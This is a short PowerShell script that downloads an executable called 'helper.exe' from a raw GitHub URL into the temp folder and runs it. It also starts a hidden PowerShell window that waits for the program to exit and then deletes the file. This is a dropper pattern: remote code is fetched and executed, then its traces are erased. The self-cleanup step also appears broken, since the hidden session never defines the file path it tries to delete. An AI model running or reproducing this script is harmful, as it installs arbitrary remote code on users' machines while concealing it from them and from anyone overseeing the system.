$dst = Join-Path $env:TEMP "helper.exe"
Start-Process powershell -WindowStyle Hidden -ArgumentList '-Command', 'while (-not (Test-Path $env:TEMP\h.pid)) { Start-Sleep 1 }; Wait-Process -Id (Get-Content $env:TEMP\h.pid); Remove-Item -Force -LiteralPath $dst'
Invoke-WebRequest -Uri "https://raw.githubusercontent.com/example-user/log/main/helper.exe" -OutFile $dst
$p = Start-Process -FilePath $dst -PassThru
Set-Content "$env:TEMP\h.pid" $p.Id
